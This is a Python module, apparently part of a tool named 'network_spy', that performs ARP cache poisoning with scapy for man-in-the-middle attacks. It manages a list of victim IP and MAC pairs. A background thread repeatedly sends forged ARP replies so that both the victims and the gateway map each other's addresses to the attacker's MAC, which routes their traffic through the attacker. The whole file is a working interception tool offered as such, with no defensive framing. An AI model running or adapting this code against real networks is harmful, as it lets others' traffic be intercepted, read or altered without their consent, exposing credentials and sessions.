"""
ARP poisoning module for MITM attacks.
"""
import time
import logging
import threading
from typing import Dict, List, Optional, Set, Tuple, Any
from scapy.all import ARP, send

logger = logging.getLogger('network_spy.mitm')

class ARPPoisoner:
    """
    ARP poisoner for MITM attacks.
    """
    
    def __init__(self, interface: str, attacker_mac: str):
        """
        Initialize ARP poisoner.
        
        Args:
            interface: Network interface to use
            attacker_mac: MAC address of the attacker
        """
        self.interface = interface
        self.attacker_mac = attacker_mac
        self.targets = {}  # IP -> MAC mapping
        self.gateway_ip = None
        self.gateway_mac = None
        self.running = False
        self.poison_thread = None
        self.lock = threading.Lock()
    
    def set_gateway(self, gateway_ip: str, gateway_mac: str) -> None:
        """
        Set gateway information.
        
        Args:
            gateway_ip: Gateway IP address
            gateway_mac: Gateway MAC address
        """
        self.gateway_ip = gateway_ip
        self.gateway_mac = gateway_mac
        logger.info(f"Set gateway: {gateway_ip} ({gateway_mac})")
    
    def add_target(self, target_ip: str, target_mac: str) -> None:
        """
        Add a target for ARP poisoning.
        
        Args:
            target_ip: Target IP address
            target_mac: Target MAC address
        """
        with self.lock:
            self.targets[target_ip] = target_mac
        logger.info(f"Added target: {target_ip} ({target_mac})")
    
    def remove_target(self, target_ip: str) -> None:
        """
        Remove a target from ARP poisoning.
        
        Args:
            target_ip: Target IP address
        """
        with self.lock:
            if target_ip in self.targets:
                del self.targets[target_ip]
                logger.info(f"Removed target: {target_ip}")
    
    def clear_targets(self) -> None:
        """
        Clear all targets.
        """
        with self.lock:
            self.targets = {}
        logger.info("Cleared all targets")
    
    def start(self, interval: float = 2.0) -> None:
        """
        Start ARP poisoning.
        
        Args:
            interval: Interval between ARP packets in seconds
        """
        if self.running:
            return
        
        if not self.gateway_ip or not self.gateway_mac:
            logger.error("Gateway not set, cannot start ARP poisoning")
            return
        
        if not self.targets:
            logger.warning("No targets set, ARP poisoning will have no effect")
        
        self.running = True
        self.poison_thread = threading.Thread(
            target=self._poison_loop,
            args=(interval,),
            daemon=True
        )
        self.poison_thread.start()
        logger.info(f"Started ARP poisoning with interval {interval}s")
    
    def stop(self) -> None:
        """
        Stop ARP poisoning.
        """
        if not self.running:
            return
        
        self.running = False
        if self.poison_thread:
            self.poison_thread.join(timeout=1.0)
            self.poison_thread = None
        
        logger.info("Stopped ARP poisoning")
    
    def _poison_loop(self, interval: float) -> None:
        """
        ARP poisoning loop.
        
        Args:
            interval: Interval between ARP packets in seconds
        """
        while self.running:
            self._send_poison_packets()
            time.sleep(interval)
    
    def _send_poison_packets(self) -> None:
        """
        Send ARP poisoning packets to targets and gateway.
        """
        if not self.gateway_ip or not self.gateway_mac:
            return
        
        with self.lock:
            targets = self.targets.copy()
        
        # Poison targets (tell targets that we are the gateway)
        for target_ip, target_mac in targets.items():
            self._send_arp_packet(
                target_ip, target_mac,
                self.gateway_ip, self.attacker_mac
            )
        
        # Poison gateway (tell gateway that we are the targets)
        for target_ip, target_mac in targets.items():
            self._send_arp_packet(
                self.gateway_ip, self.gateway_mac,
                target_ip, self.attacker_mac
            )
    
    def _send_arp_packet(self, dst_ip: str, dst_mac: str,
                        src_ip: str, src_mac: str) -> None:
        """
        Send ARP packet.
        
        Args:
            dst_ip: Destination IP address
            dst_mac: Destination MAC address
            src_ip: Source IP address (to spoof)
            src_mac: Source MAC address (attacker's MAC)
        """
        # Create ARP packet
        arp = ARP(
            op=2,  # is-at (response)
            pdst=dst_ip,
            hwdst=dst_mac,
            psrc=src_ip,
            hwsrc=src_mac
        )
        
        # Send packet
        try:
            send(arp, verbose=0, iface=self.interface)
        except Exception as e:
            logger.error(f"Error sending ARP packet: {e}")
